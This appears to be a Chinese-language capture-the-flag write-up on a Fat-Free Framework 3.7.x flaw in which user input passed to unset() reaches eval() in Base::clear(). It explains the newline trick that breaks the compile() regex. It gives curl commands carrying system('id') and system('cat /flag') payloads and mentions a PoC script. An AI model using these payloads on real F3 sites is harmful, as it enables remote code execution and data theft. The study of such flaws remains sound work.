---
title: Fat-Free Framework 3.7.x 属性名注入：unset($f3->$input) 经 clear() 落入 eval
category: web
source_run: run-0009
date: 2026-12-11
tags: [PHP, Fat-Free Framework, F3, eval 注入, unset, 源码泄露, DASCTF]
---

## 题目特征

- PHP 应用，源码里出现 `$a=$_GET['a']; unset($f3->$a);` 这类**把用户输入当属性名**的写法。
- 报错 trace 落在 `lib/base.php` 的 `Base->clear()` / `Base->offsetUnset()`——这说明链已经走到 `unset` 魔法方法里了。
- F3 版本 3.7.2 / 3.7.3（`/composer.json` 的 Last-Modified、报错行号 2266/2303 与 3.7.3 源码逐行吻合）。
- 常见伴随：`DEBUG=3` + `highlight_file(__FILE__)` 直接回显源码，`/composer.json`、`/config.ini`、`/readme.md` 可读——先拿源码定链，别急着盲打。

## 关键步骤

### 认链：unset 不是"删除"，是 eval

`unset($f3->$key)` → `Base::__unset()` → `offsetUnset()` → `clear()`，而 `clear()` 里是：

```php
eval('unset('.$val.');');          // $val = compile('@hive.'.$key, FALSE)
```

`compile(..., FALSE)` 把一个形如 `hive.键` 的字符串转成 PHP 表达式。它的正则 `\..+` **不匹配换行**：键里塞一个换行，`.x` 之后的内容就会原样进入 `eval`，于是 `);` 断句、任意 PHP 代码执行。

### 断句要点

- 键名先拼成 `$this->hive['<键>']`，键会被 `var_export` 成带引号的字面量，所以**换行要放在键名里**，payload 形如 `x\n);<code>;//`。
- 末尾的 `;//` 用来注释掉 `eval` 原本补上的 `);`。
- 空参数或普通键只会让 `eval` 报语法错（`unset($this->hive.);`）——报错本身就是 sink 存在的证据，据此可确认版本行为。

### 取 flag 别被环境变量骗

本题 `/flag` 是真题文件，环境变量 `FLAG=flag_not_here` 是干扰项：**先 `ls /` 再读文件**，不要看见 `FLAG` 环境变量就提交。

## 可复用命令

```bash
# 单请求验证（目标换成自己的实例地址）
curl -s 'http://<TARGET>/index.php' --get --data-urlencode $'a=x\n);system(\'id\');//'

# 读 flag
curl -s 'http://<TARGET>/index.php' --get --data-urlencode $'a=x\n);system(\'cat /flag\');//'
```

```bash
# 该 run 留下的成型 PoC（本质就是上面那条 payload 的封装）
python3 shared/poc_f3_rce.py 'system("cat /flag");'
```

## 踩坑 / 失败路径

- **盲打 SSTI/命令注入**：这是个表达式拼接洞，不是模板注入；源码里 `unset($f3->$a)` 一眼就该定链。
- **直接访问 `/lib/base.php` 想读源码**：返回 200 空体（被 PHP 执行了），源码要从 `composer.json` 的包版本对官方源码逐行核对。
- **只跑 `id` 不读文件**：命令执行成功不代表拿到了真 flag，本题环境变量是陷阱。
- **删掉 `;//`**：eval 尾部会拼上 `);`，没有注释就会语法错误，什么也执行不了。
